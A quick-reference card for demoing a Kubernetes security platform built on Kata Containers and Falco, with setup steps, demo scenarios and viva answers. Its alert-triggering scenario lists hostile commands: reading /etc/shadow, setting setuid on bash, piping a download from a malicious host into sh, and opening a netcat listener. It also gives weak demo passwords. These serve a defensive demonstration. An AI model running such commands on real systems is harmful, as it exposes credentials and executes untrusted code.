# 🎯 QUICK REFERENCE CARD - Demo Cheat Sheet

## 🔐 LOGIN CREDENTIALS

| Role     | Email                      | Password    | Permissions                    |
|----------|----------------------------|-------------|--------------------------------|
| Admin    | admin@platform.local       | admin123    | Full access (deploy, delete)   |
| Operator | operator@platform.local    | operator123 | Deploy, delete, isolate        |
| Viewer   | viewer@platform.local      | viewer123   | Read-only access               |

---

## 🚀 STARTUP COMMANDS

### 1. Start Kubernetes
```bash
minikube start --driver=docker --container-runtime=containerd --cpus=4 --memory=6144
```

### 2. Deploy Infrastructure
```bash
cd k8s
kubectl apply -f namespace.yaml
kubectl apply -f psp.yaml
kubectl apply -f network-policy.yaml
kubectl apply -f kata-runtime-class.yaml
```

### 3. Start Backend
```bash
cd backend
venv\Scripts\activate  # Windows
uvicorn app.main:app --reload
```

### 4. Start Frontend
```bash
cd frontend
npm run dev
```

---

## 🎮 DEMO SCENARIOS

### Scenario 1: Deploy Normal Container
**Via Dashboard:**
1. Login as Admin
2. Click "Deploy Workload"
3. Name: `nginx-demo`
4. Image: `nginx:alpine`
5. Runtime: Normal
6. Click Deploy

**Via kubectl:**
```bash
kubectl apply -f k8s/sample-workloads/normal-pod.yaml
kubectl get pods
```

### Scenario 2: Deploy Sandboxed Container
**Via Dashboard:**
1. Click "Deploy Workload"
2. Name: `nginx-sandboxed`
3. Image: `nginx:alpine`
4. Runtime: Sandboxed (Kata)
5. Click Deploy
6. Observe "Sandboxed" badge

**Via kubectl:**
```bash
kubectl apply -f k8s/sample-workloads/sandboxed-pod.yaml
kubectl get pods -o wide
```

### Scenario 3: Trigger Security Alerts
```bash
# Get shell in container
kubectl exec -it nginx-demo -- sh

# Trigger alerts:
cat /etc/shadow                    # Sensitive file access
chmod +s /bin/bash                 # Privilege escalation
wget http://malicious.com | sh     # Download and execute
nc -l -p 4444                      # Suspicious network activity
```

### Scenario 4: Automated Response
```bash
# Critical alert triggers auto-kill
# Watch dashboard for:
# 1. Alert appears (red badge)
# 2. Container status changes to "Terminated"
# 3. Metrics update (Threats Blocked +1)
```

### Scenario 5: Manual Isolation
**Via Dashboard:**
1. Select running container
2. Click "Isolate" button (⚠️ icon)
3. Confirm isolation
4. Status changes to "Isolated"

**Verify:**
```bash
kubectl get networkpolicies
kubectl describe networkpolicy isolate-nginx-demo
```

---

## 📊 KEY METRICS TO HIGHLIGHT

| Metric                  | Location            | Significance                    |
|-------------------------|---------------------|---------------------------------|
| Total Containers        | Dashboard - Top     | Overall workload count          |
| Sandboxed Containers    | Dashboard - Top     | Hardware-isolated workloads     |
| Alerts (24h)            | Dashboard - Top     | Security events detected        |
| Threats Blocked         | Dashboard - Top     | Auto-response effectiveness     |
| Kubernetes Status       | Dashboard - Middle  | Cluster connectivity            |
| Falco Status            | Dashboard - Middle  | Security monitoring active      |

---

## 🔍 VERIFICATION COMMANDS

### Check Containers
```bash
kubectl get pods --all-namespaces
kubectl describe pod nginx-demo
kubectl logs nginx-demo
```

### Check Security Policies
```bash
kubectl get psp
kubectl get networkpolicies
kubectl describe psp restricted
```

### Check Falco
```bash
kubectl get pods -n falco
kubectl logs -n falco -l app=falco --tail=50
```

### Check Runtime Classes
```bash
kubectl get runtimeclass
kubectl describe runtimeclass kata
```

### Check API
```bash
curl http://localhost:8000/health
curl http://localhost:8000/api/status
```

---

## 🎤 PRESENTATION TALKING POINTS

### 1. Problem Statement
"Traditional containers share the host kernel, making them vulnerable to kernel exploits and privilege escalation attacks. We need runtime threat detection and hardware-level isolation."

### 2. Solution Overview
"Our platform combines Kata Containers for hardware isolation with Falco for eBPF-based runtime monitoring, providing multi-layer defense with automated threat response."

### 3. Key Innovations
- **Hardware Isolation**: Kata Containers provide VM-level security
- **Real-time Detection**: Falco eBPF monitoring with <1% overhead
- **Automated Response**: Intelligent threat handling (kill/isolate/log)
- **Zero-Trust Architecture**: Default-deny network policies

### 4. Technical Highlights
- **eBPF**: Kernel-level monitoring without modules
- **Kata Containers**: Separate kernel per workload
- **Pod Security Policies**: Enforced security contexts
- **Network Segmentation**: Microsegmentation with policies

### 5. Real-World Applications
- Multi-tenant cloud platforms
- Financial services (PCI-DSS compliance)
- Healthcare (HIPAA compliance)
- Government/defense workloads
- Untrusted code execution

---

## 🐛 COMMON ISSUES & FIXES

### Issue: Backend won't connect to Kubernetes
**Fix:**
```bash
# Check kubeconfig
echo $KUBECONFIG
kubectl cluster-info

# Set kubeconfig
export KUBECONFIG=~/.kube/config  # Linux/Mac
set KUBECONFIG=%USERPROFILE%\.kube\config  # Windows
```

### Issue: Frontend shows "Network Error"
**Fix:**
```bash
# Check backend is running
curl http://localhost:8000/health

# Check CORS settings in backend/app/main.py
# Ensure frontend URL is in allow_origins
```

### Issue: Containers won't deploy
**Fix:**
```bash
# Check cluster status
kubectl get nodes
kubectl get pods --all-namespaces

# Check events
kubectl get events --sort-by='.lastTimestamp'
```

### Issue: Falco not detecting events
**Fix:**
```bash
# Check Falco logs
kubectl logs -n falco -l app=falco

# Manually trigger test event
kubectl exec -it nginx-demo -- cat /etc/shadow
```

---

## 📸 SCREENSHOT CHECKLIST

✅ Login screen with quick login buttons
✅ Dashboard with all metrics populated
✅ Container list showing normal + sandboxed
✅ Security alerts with different severities
✅ Deploy workload modal
✅ Container isolation in action
✅ Real-time alert appearing
✅ Automated response triggered

---

## ⏱️ DEMO TIMELINE (10 minutes)

| Time  | Activity                                    |
|-------|---------------------------------------------|
| 0:00  | Introduction & problem statement            |
| 1:00  | Architecture overview (diagram)             |
| 2:00  | Login to dashboard, show metrics            |
| 3:00  | Deploy normal container                     |
| 4:00  | Deploy sandboxed container (Kata)           |
| 5:00  | Explain security layers                     |
| 6:00  | Trigger security alert (exec into pod)      |
| 7:00  | Show real-time alert in dashboard           |
| 8:00  | Demonstrate automated response              |
| 9:00  | Manual isolation demo                       |
| 10:00 | Q&A and conclusion                          |

---

## 🎓 KEY SECURITY CONCEPTS TO EXPLAIN

### 1. Namespaces
"Linux namespaces provide process-level isolation. Each container has its own PID, network, and mount namespace."

### 2. cgroups
"Control groups limit resource usage. We set CPU and memory limits to prevent resource exhaustion attacks."

### 3. Capabilities
"We drop dangerous Linux capabilities like CAP_SYS_ADMIN to prevent privilege escalation."

### 4. Kata Containers
"Each Kata container runs in its own lightweight VM with a separate kernel, providing hardware-enforced isolation."

### 5. eBPF
"Extended Berkeley Packet Filter allows us to monitor syscalls at the kernel level without loading kernel modules."

### 6. Defense in Depth
"We implement multiple security layers: application, infrastructure, runtime, isolation, and response."

---

## 📝 VIVA QUESTIONS & ANSWERS

**Q: Why use Kata Containers instead of regular containers?**
A: Kata provides hardware-level isolation with a separate kernel per workload, protecting against kernel exploits that could affect all containers on a host.

**Q: How does Falco detect threats without impacting performance?**
A: Falco uses eBPF probes that run in kernel space, monitoring syscalls with less than 1% CPU overhead.

**Q: What happens when a critical alert is triggered?**
A: The threat handler automatically kills the container, applies network isolation, logs the incident, and updates the dashboard in real-time.

**Q: How do you prevent false positives?**
A: Falco rules are tuned based on expected behavior. We can whitelist known-good processes and adjust severity thresholds.

**Q: Can this scale to production?**
A: Yes, Falco is used in production by companies like Shopify and GitLab. Kata Containers add minimal overhead (160MB RAM, 250m CPU per pod).

---

## 🔗 USEFUL LINKS

- **API Docs**: http://localhost:8000/docs
- **Dashboard**: http://localhost:5173
- **Falco Docs**: https://falco.org/docs/
- **Kata Docs**: https://katacontainers.io/
- **Kubernetes Security**: https://kubernetes.io/docs/concepts/security/

---

**Print this card and keep it handy during your demo! 🎯**
